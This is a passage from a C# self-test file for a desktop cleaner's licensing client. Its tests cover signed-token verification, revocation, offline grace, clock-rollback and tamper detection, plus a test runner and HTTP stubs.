        return TokenCodec.Encode(tok, SignBytes(tok.CanonicalBytes(), priv));
    }

    // Direct verification: good token accepted; wrong key rejected.
    Assert(verifier.Verify(SignToken("PRO")).Ok, "signed token verifies");
    var (otherPub, _) = GenKey();
    var wrongVerifier = new TokenVerifier(new Dictionary<string, byte[]> { ["k-test"] = otherPub }, TrustedKeys.Issuer, TrustedKeys.Audience, TrustedKeys.Product);
    Assert(wrongVerifier.Verify(SignToken("PRO")).Error == TokenVerifyError.BadSignature, "wrong key rejected");

    var handler = new StubLicenseHandler(() => SignToken("PRO"));
    var api = new LicenseApiClient(new HttpClient(handler), "https://license.test.local");
    var store = new MemLicenseStore();
    var mgr = new LicenseManager(api, store, verifier, "0.7.0");

    Assert(!mgr.Evaluate().PremiumEnabled, "no premium before activation");
    var login = mgr.LoginAsync("buyer@example.com", "password123").GetAwaiter().GetResult();
    Assert(login.Ok && mgr.LoggedIn, "login ok");
    var act = mgr.ActivateAsync("lic1", "PC").GetAwaiter().GetResult();
    Assert(act.Ok && act.Status == "Active", "activate ok: " + act.Message);
    var e = mgr.Evaluate();
    Assert(e.PremiumEnabled && e.HasFeature(AditCleaner.Licensing.Features.RealtimeProtection), "premium on with feature");

    // Server revokes → client enforces it at the next validation and offline afterwards.
    handler.Revoked = true;
    var val = mgr.ValidateAsync().GetAwaiter().GetResult();
    Assert(val.Status == "Revoked", "server revoked: " + val.Status);
    Assert(!mgr.Evaluate().PremiumEnabled, "premium off after revoke");

    // Persisted state: a fresh manager over the same store stays revoked.
    Assert(!new LicenseManager(api, store, verifier, "0.7.0").Evaluate().PremiumEnabled, "revoked persisted across restart");

    // The embedded production key is configured, and it does not accept tokens signed by any other key.
    Assert(TrustedKeys.Configured, "production key configured");
    Assert(TrustedKeys.CreateVerifier().Verify(SignToken("PRO")).Error == TokenVerifyError.UnknownKeyId, "embedded verifier rejects a foreign kid");
});

TestSync("Licensing client: heartbeat, clock, device binding, refusals, HTTP failures and tamper reports", () =>
{
    var g = new Ed25519KeyPairGenerator();
    g.Init(new Ed25519KeyGenerationParameters(new SecureRandom()));
    var kp = g.GenerateKeyPair();
    var priv = (Ed25519PrivateKeyParameters)kp.Private;
    var verifier = new TokenVerifier(new Dictionary<string, byte[]> { ["k"] = ((Ed25519PublicKeyParameters)kp.Public).GetEncoded() },
        TrustedKeys.Issuer, TrustedKeys.Audience, TrustedKeys.Product);
    var start = new DateTimeOffset(2026, 12, 1, 0, 0, 0, TimeSpan.Zero);
    var server = new FakeClock { Now = start };   // server time and local time are moved separately
    var local = new FakeClock { Now = start };
    void Both(TimeSpan t) { server.Now += t; local.Now += t; }

    string Token(string device = "hw-test", string license = "lic1")
    {
        long iat = server.Now.ToUnixTimeSeconds();
        var t = new EntitlementToken
        {
            KeyId = "k", Issuer = TrustedKeys.Issuer, Audience = TrustedKeys.Audience, Product = TrustedKeys.Product,
            LicenseId = license, CustomerId = "c", DeviceId = device, PlanCode = "PRO", Features = [AditCleaner.Licensing.Features.UpdateCenter],
            IssuedAtUnix = iat, ExpiresAtUnix = start.AddDays(30).ToUnixTimeSeconds(), OfflineValidUntilUnix = iat + 72 * 3600, Nonce = Guid.NewGuid().ToString("N"),
        };
        var signer = new Ed25519Signer();
        signer.Init(true, priv);
        var bytes = t.CanonicalBytes();
        signer.BlockUpdate(bytes, 0, bytes.Length);
        return TokenCodec.Encode(t, signer.GenerateSignature());
    }
    string Good(string? token = null) => $"{{\"ok\":true,\"status\":\"Active\",\"token\":\"{token ?? Token()}\",\"remainingDays\":30,\"expiresAtUtc\":null,\"message\":\"ok\"}}";
    const string Refused = "{\"ok\":false,\"status\":\"Active\",\"token\":null,\"remainingDays\":0,\"expiresAtUtc\":null,\"message\":\"Perangkat ini sudah dinonaktifkan.\"}";
    const string Revoked = "{\"ok\":false,\"status\":\"Revoked\",\"token\":null,\"remainingDays\":0,\"expiresAtUtc\":null,\"message\":\"dicabut\"}";

    var http = new ScriptedHandler { License = () => (HttpStatusCode.OK, Good()) };
    var store = new MemLicenseStore();
    var api = new LicenseApiClient(new HttpClient(http), "https://license.test.local");
    LicenseManager New() => new(api, store, verifier, "0.7.0", time: local);
    var hour = TimeSpan.FromHours(1);
    LicenseApiResult? Beat(LicenseManager m) => m.RefreshIfDueAsync(12 * hour).GetAwaiter().GetResult();
    LicenseApiResult Activate(LicenseManager m, string id = "lic1") => m.ActivateAsync(id, "PC").GetAwaiter().GetResult();

    var mgr = New();
    Assert(Beat(mgr) is null && http.Calls.Count == 0, "no license: heartbeat stays offline");
    Assert(mgr.RegisterAsync("a@b.c", "password123").GetAwaiter().GetResult().Ok && mgr.LoggedIn && http.Calls[^1].EndsWith("/auth/register"), "register signs in");
    Assert(Activate(mgr).Ok && mgr.IsPremium, "activated");

    // Heartbeat asks the server only when due, and keeps premium alive well past the 72-hour window.
    int calls = http.Calls.Count;
    Both(11 * hour);
    Assert(Beat(mgr) is null && http.Calls.Count == calls, "not due yet");
    for (int i = 0; i < 10; i++) { Both(13 * hour); Assert(Beat(mgr) is { Ok: true }, "due: validated"); }
    Assert(mgr.IsPremium && http.Calls.Count == calls + 10, "premium kept for days without a manual check");

    // 429 with an empty body, 5xx and HTML error pages: not a decision, offline grace applies, then ends at 72 h.
    foreach (var (code, body) in new[] { ((HttpStatusCode)429, ""), (HttpStatusCode.BadGateway, "<html>"), (HttpStatusCode.OK, "[]") })
    {
        http.License = () => (code, body);
        var bad = mgr.ValidateAsync().GetAwaiter().GetResult();
        Assert(!bad.Ok && !bad.ServerDecision && bad.Message.Length > 0 && mgr.IsPremium, $"HTTP {(int)code} keeps premium: {bad.Message}");
    }
    Both(73 * hour);
    Assert(Beat(mgr) is { Ok: false } && !mgr.IsPremium, "offline window ends");
    http.License = () => (HttpStatusCode.OK, Good());
    Assert(Beat(mgr) is { Ok: true } && mgr.IsPremium, "restored automatically once the server answers");

    // The other process (background monitor) shares the store: each sees what the other saved.
    var monitor = New();
    monitor.SignOutAsync().GetAwaiter().GetResult();
    Assert(mgr.LoggedIn && Beat(mgr) is null && !mgr.LoggedIn, "heartbeat picks up a sign-out from the other process");
    mgr.LoginAsync("a@b.c", "password123").GetAwaiter().GetResult();

    // A clock that ran ahead and was corrected: suspected once, reported once, cleared by an online validation.
    local.Now += TimeSpan.FromDays(5);
    Beat(mgr);
    local.Now -= TimeSpan.FromDays(5);
    mgr = New();
    Assert(mgr.Evaluate().ClockRollbackSuspected && !mgr.IsPremium, "rollback suspected");
    Assert(Beat(mgr) is { Ok: true } && mgr.IsPremium && http.Events.Count == 1 && http.Events[0].Contains("clock_rollback"), "validation confirms the clock; one report");

    // Tampered and copied tokens grant nothing, are reported once per day, and heal online.
    var good = store.Load();
    string wire = good.Snapshot.TokenWire!;
    store.Save(good with { Snapshot = good.Snapshot with { TokenWire = wire[..^6] + (wire.EndsWith("AAAAAA") ? "BBBBBB" : "AAAAAA") } });
    mgr = New();
    Assert(!mgr.IsPremium && Beat(mgr) is { Ok: true } && mgr.IsPremium && http.Events.Count == 2 && http.Events[1].Contains("token_tampered"), "tampered token");
    store.Save(store.Load() with { Snapshot = good.Snapshot with { TokenWire = Token(device: "other-pc") } });
    mgr = New();
    Assert(!mgr.IsPremium && Beat(mgr) is { Ok: true } && http.Events.Count == 3 && http.Events[2].Contains("token_device_mismatch"), "copied token");
    store.Save(store.Load() with { Snapshot = good.Snapshot with { TokenWire = Token(device: "other-pc") } });
    Beat(mgr);
    Assert(http.Events.Count == 3, "same observation is not repeated within a day");

    // A signed answer that is for another device or license is refused, and says so.
    http.License = () => (HttpStatusCode.OK, Good(Token(device: "other-pc")));
    Assert(mgr.ValidateAsync().GetAwaiter().GetResult() is { Ok: false } x && x.Message.Contains("diverifikasi") && mgr.IsPremium, "foreign token ignored");

    // Trying someone's revoked id must not disturb the license in use.
    http.License = () => (HttpStatusCode.OK, Revoked);
    Assert(!Activate(mgr, "lic-other").Ok && mgr.IsPremium && mgr.LicenseId == "lic1", "current license untouched");

    // The server no longer accepts this device: premium ends now, not after 72 hours.
    http.License = () => (HttpStatusCode.OK, Refused);
    Assert(mgr.ValidateAsync().GetAwaiter().GetResult() is { Ok: false } && !mgr.IsPremium && mgr.LicenseId == "lic1", "replaced device loses premium");

    // Session expiry signs out but keeps the offline window.
    http.License = () => (HttpStatusCode.OK, Good());
    Assert(Activate(mgr).Ok && mgr.IsPremium, "active again");
    http.License = () => (HttpStatusCode.Unauthorized, "");
    mgr.ValidateAsync().GetAwaiter().GetResult();
    Assert(!mgr.LoggedIn && mgr.IsPremium, "session expired: sign in again, premium still in grace");

    // Expired stays visible as expired.
    Both(TimeSpan.FromDays(31));
    Assert(mgr.Evaluate().Status == LicenseStatus.Expired, "expired");
    Assert(new LicenseApiClient(new HttpClient(http), TrustedKeys.ServerUrl).IsConfigured, "embedded server URL is https");
});

Test("Licensing storage: named values are separate from the settings JSON", async () =>
{
    var store = new SqliteStore(Path.Combine(work, "lic-values.db"));
    await store.InitializeAsync();
    Assert(await store.GetValueAsync("license") is null, "empty at first");
    await store.SetValueAsync("license", "one");
    await store.SetValueAsync("license", "two");
    await store.SaveSettingsAsync(new AppSettings { ScanThreads = 3 });
    Assert(await store.GetValueAsync("license") == "two" && (await store.LoadSettingsAsync()).ScanThreads == 3, "independent");
});

// ================================ Runner ================================

int passed = 0, failed = 0;
Console.WriteLine($"Adit Cleaner self-test — {tests.Count} tests, signature DB {sigDb.Version}");
foreach (var (name, body) in tests)
{
    try
    {
        await body();
        passed++;
        Console.WriteLine($"  PASS  {name}");
    }
    catch (Exception ex)
    {
        failed++;
        Console.ForegroundColor = ConsoleColor.Red;
        Console.WriteLine($"  FAIL  {name}\n        {ex.GetType().Name}: {ex.Message}\n{ex.StackTrace?.Split('\n').FirstOrDefault(l => l.Contains("Program.cs"))}");
        Console.ResetColor();
    }
}
if (Environment.GetEnvironmentVariable("ADIT_KEEP") is null) { try { Directory.Delete(work, true); } catch { } } else Console.WriteLine("kept " + work);
Console.WriteLine($"\n{passed} passed, {failed} failed");
return failed == 0 ? 0 : 1;

static void Assert(bool condition, string message)
{
    if (!condition) throw new Exception("Assertion failed: " + message);
}

static void Throws<T>(Action a) where T : Exception
{
    try { a(); }
    catch (T) { return; }
    throw new Exception($"Expected {typeof(T).Name}");
}

static string Describe(ScriptAnalysis a) =>
    $"{a.Verdict}/{a.Risk} score={a.Score} [{string.Join(", ", a.Findings.Select(f => $"{f.RuleId}@{f.Line}"))}]";

// -------------------------------------------------------------------------- licensing test doubles

sealed class StubLicenseHandler(Func<string> tokenFactory) : HttpMessageHandler
{
    public bool Revoked;

    protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
    {
        string path = request.RequestUri!.AbsolutePath;
        var code = HttpStatusCode.OK;
        string json;
        if (path.EndsWith("/auth/login"))
            json = "{\"token\":\"jwt-test\",\"customerId\":\"cust1\",\"email\":\"buyer@example.com\"}";
        else if (path.EndsWith("/licenses/activate") || path.EndsWith("/licenses/validate") || path.EndsWith("/licenses/heartbeat"))
            json = Revoked
                ? "{\"ok\":false,\"status\":\"Revoked\",\"statusText\":\"Dicabut\",\"token\":null,\"remainingDays\":0,\"expiresAtUtc\":null,\"message\":\"Lisensi dicabut.\"}"
                : $"{{\"ok\":true,\"status\":\"Active\",\"statusText\":\"Aktif\",\"token\":\"{tokenFactory()}\",\"remainingDays\":30,\"expiresAtUtc\":\"{DateTimeOffset.UtcNow.AddDays(30):O}\",\"message\":\"ok\"}}";
        else { code = HttpStatusCode.NotFound; json = "{}"; }
        return Task.FromResult(new HttpResponseMessage(code) { Content = new StringContent(json, Encoding.UTF8, "application/json") });
    }
}

sealed class MemLicenseStore : ILicenseStore
{
    private PersistedLicenseState _state = new() { HardwareId = "hw-test" };
    public PersistedLicenseState Load() => _state;
    public void Save(PersistedLicenseState state) => _state = state;
}

sealed class FakeClock : TimeProvider
{
    public DateTimeOffset Now;
    public override DateTimeOffset GetUtcNow() => Now;
}

sealed class ScriptedHandler : HttpMessageHandler
{
    public required Func<(HttpStatusCode, string)> License;
    public readonly List<string> Calls = [];
    public readonly List<string> Events = [];

    protected override async Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
    {
        string path = request.RequestUri!.AbsolutePath;
        if (path.EndsWith("/security/events"))
        {
            Events.Add(await request.Content!.ReadAsStringAsync(ct));
            return new HttpResponseMessage(HttpStatusCode.Accepted);
        }
        Calls.Add(path);
        var (code, body) = path.Contains("/auth/") ? (HttpStatusCode.OK, "{\"token\":\"jwt\",\"customerId\":\"c\"}") : License();
        return new HttpResponseMessage(code) { Content = new StringContent(body, Encoding.UTF8, "application/json") };
    }
}
